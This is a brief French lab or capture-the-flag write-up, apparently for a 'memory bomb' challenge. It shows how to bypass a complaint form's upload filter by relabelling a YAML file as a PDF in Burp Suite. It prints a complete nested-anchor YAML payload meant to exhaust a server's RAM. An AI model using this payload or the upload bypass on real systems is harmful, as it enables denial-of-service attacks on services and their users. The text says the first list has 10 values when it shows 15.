memory bomb

on sait que la faille vient du customer complain car c'est la qu'on peut uploader des fichiers.
on peut uploader des pdf, des xml des zip et de yaml.

on va utiliser les yaml mais déguisé en pdf pour tromper les défenses du site:
cad quon envoie un fichier .pdf mais qu'on modifie dans burpsuite (jai essayé sans passé par le pdf mais ça n'a pas marché).
on met :

a: &a [_,_,_,_,_,_,_,_,_,_,_,_,_,_,_]
b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a,*a]
c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b,*b]
d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c,*c]
e: &e [*d,*d,*d,*d,*d,*d,*d,*d,*d,*d]
f: &f [*e,*e,*e,*e,*e,*e,*e,*e,*e,*e]
g: &g [*f,*f,*f,*f,*f,*f,*f,*f,*f,*f]
h: &h [*g,*g,*g,*g,*g,*g,*g,*g,*g,*g]
i: &i [*h,*h,*h,*h,*h,*h,*h,*h,*h,*h]

ce script déclare une variable a, qui contient 10 valeurs (_,_,_,...) puis déclare une variable b qui contient 10x a et ainsi de suite jusqu'a faire une liste de 1.5 milliards déléments, et quand le serveur parse le yaml il doit donc les stocker et le serveur n'a pas suffisament de RAM et BOOM! timeout.
